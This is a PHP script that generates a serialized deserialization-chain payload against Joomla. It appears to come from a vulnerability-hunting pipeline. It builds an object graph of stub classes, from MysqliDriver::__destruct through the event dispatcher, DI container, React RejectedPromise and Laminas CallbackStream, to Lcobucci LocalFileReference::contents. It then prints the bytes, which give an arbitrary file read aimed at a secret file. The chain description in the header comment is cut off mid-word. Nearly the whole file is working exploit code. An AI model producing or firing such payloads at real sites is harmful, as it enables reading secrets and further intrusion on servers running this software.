<?php
/**
 * PHP deserialization-chain payload generator
 * project: joomla  chain: fr-j-lazy-jwt
 * chain: H2 `Joomla\Database\Mysqli\MysqliDriver::__destruct` → `DatabaseDriver::disconnect` → `Dispatcher::dispatch → H2 → T3 `Joomla\Event\LazyServiceEventListener::__invoke` → `Joomla\DI\Container::get()` → `call_user_func([$service,$method],$event)` → nested H1 `RejectedPromise::__destruct` → T1 `Callbac
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_fr-j-lazy-jwt.php > payload.ser
 */

namespace Joomla\Database\Mysqli {
#[\AllowDynamicProperties]
class MysqliDriver {
    public $database;
    public $name;
    public $serverType;
    public $connection;
    public $count;
    public $cursor;
    public $executed;
    public $limit;
    public $nameQuote;
    public $nullDate;
    public $offset;
    public $options;
    public $sql;
    public $statement;
    public $tablePrefix;
    public $utf;
    public $errorNum;
    public $errorMsg;
    public $transactionDepth;
    public $factory;
    public $monitor;
    public $dispatcher;
    public $utf8mb4;
    public $mariadb;
}
}

namespace Joomla\Event {
#[\AllowDynamicProperties]
class Dispatcher {
    public $events;
    public $listeners;
}

#[\AllowDynamicProperties]
class LazyServiceEventListener {
    public $container;
    public $serviceId;
    public $method;
}
}

namespace Joomla\DI {
#[\AllowDynamicProperties]
class Container {
    public $aliases;
    public $resources;
    public $parent;
    public $tags;
}

#[\AllowDynamicProperties]
class ContainerResource {
    public $container;
    public $instance;
    public $factory;
    public $shared;
    public $protected;
}
}

namespace React\Promise\Internal {
#[\AllowDynamicProperties]
class RejectedPromise {
    public $reason;
    public $handled;
}
}

namespace Laminas\Diactoros {
#[\AllowDynamicProperties]
class CallbackStream {
    public $callback;
}
}

namespace Lcobucci\JWT\Signer\Key {
#[\AllowDynamicProperties]
class LocalFileReference {
    public $path;
    public $passphrase;
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
// no enums/internal-class objects in this chain; generation is fully standalone (framework not needed)

\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if (method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('Joomla\\Database\\Mysqli\\MysqliDriver'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00Joomla\\Database\\DatabaseDriver\x00database", "name", "serverType", "\x00*\x00connection", "\x00*\x00count", "\x00*\x00cursor", "\x00*\x00executed", "\x00*\x00limit", "\x00*\x00nameQuote", "\x00*\x00nullDate", "\x00*\x00offset", "\x00*\x00options", "\x00*\x00sql", "\x00*\x00statement", "\x00*\x00tablePrefix", "\x00*\x00utf", "\x00*\x00errorNum", "\x00*\x00errorMsg", "\x00*\x00transactionDepth", "\x00*\x00factory", "\x00*\x00monitor", "\x00Joomla\\Database\\DatabaseDriver\x00dispatcher", "\x00*\x00utf8mb4", "\x00*\x00mariadb"];
setp($v1, "database", null);
setp($v1, "name", "mysqli");
setp($v1, "serverType", null);
setp($v1, "connection", null);
setp($v1, "count", 0);
setp($v1, "cursor", null);
setp($v1, "executed", false);
setp($v1, "limit", 0);
setp($v1, "nameQuote", "`");
setp($v1, "nullDate", "0000-00-00 00:00:00");
setp($v1, "offset", 0);
setp($v1, "options", null);
setp($v1, "sql", null);
setp($v1, "statement", null);
setp($v1, "tablePrefix", null);
setp($v1, "utf", true);
setp($v1, "errorNum", 0);
setp($v1, "errorMsg", null);
setp($v1, "transactionDepth", 0);
setp($v1, "factory", null);
setp($v1, "monitor", null);
$v23 = (new \ReflectionClass('Joomla\\Event\\Dispatcher'))->newInstanceWithoutConstructor();
$v23->__props = ["\x00*\x00events", "\x00*\x00listeners"];
setp($v23, "events", []);
$v27 = (new \ReflectionClass('Joomla\\Event\\LazyServiceEventListener'))->newInstanceWithoutConstructor();
$v27->__props = ["\x00Joomla\\Event\\LazyServiceEventListener\x00container", "\x00Joomla\\Event\\LazyServiceEventListener\x00serviceId", "\x00Joomla\\Event\\LazyServiceEventListener\x00method"];
$v28 = (new \ReflectionClass('Joomla\\DI\\Container'))->newInstanceWithoutConstructor();
$v28->__props = ["\x00*\x00aliases", "\x00*\x00resources", "\x00*\x00parent", "\x00*\x00tags"];
setp($v28, "aliases", []);
$v31 = (new \ReflectionClass('Joomla\\DI\\ContainerResource'))->newInstanceWithoutConstructor();
$v31->__props = ["\x00Joomla\\DI\\ContainerResource\x00container", "\x00Joomla\\DI\\ContainerResource\x00instance", "\x00Joomla\\DI\\ContainerResource\x00factory", "\x00Joomla\\DI\\ContainerResource\x00shared", "\x00Joomla\\DI\\ContainerResource\x00protected"];
setp($v31, "container", null);
$v33 = (new \ReflectionClass('React\\Promise\\Internal\\RejectedPromise'))->newInstanceWithoutConstructor();
$v33->__props = ["\x00React\\Promise\\Internal\\RejectedPromise\x00reason", "\x00React\\Promise\\Internal\\RejectedPromise\x00handled"];
$v34 = (new \ReflectionClass('Laminas\\Diactoros\\CallbackStream'))->newInstanceWithoutConstructor();
$v34->__props = ["\x00*\x00callback"];
$v36 = (new \ReflectionClass('Lcobucci\\JWT\\Signer\\Key\\LocalFileReference'))->newInstanceWithoutConstructor();
$v36->__props = ["\x00Lcobucci\\JWT\\Signer\\Key\\LocalFileReference\x00path", "\x00Lcobucci\\JWT\\Signer\\Key\\LocalFileReference\x00passphrase"];
setp($v36, "path", "exh/proof/fr-j-lazy-jwt-secret.txt");
setp($v36, "passphrase", "");
setp($v34, "callback", [0 => $v36, 1 => "contents"]);
setp($v33, "reason", $v34);
setp($v33, "handled", false);
setp($v31, "instance", $v33);
setp($v31, "factory", null);
setp($v31, "shared", true);
setp($v31, "protected", false);
setp($v28, "resources", ["exh" => $v31]);
setp($v28, "parent", null);
setp($v28, "tags", []);
setp($v27, "container", $v28);
setp($v27, "serviceId", "exh");
setp($v27, "method", "__destruct");
setp($v23, "listeners", ["onAfterDisconnect" => [0 => $v27]]);
setp($v1, "dispatcher", $v23);
setp($v1, "utf8mb4", false);
setp($v1, "mariadb", false);

echo hunt_ws($v1);
}
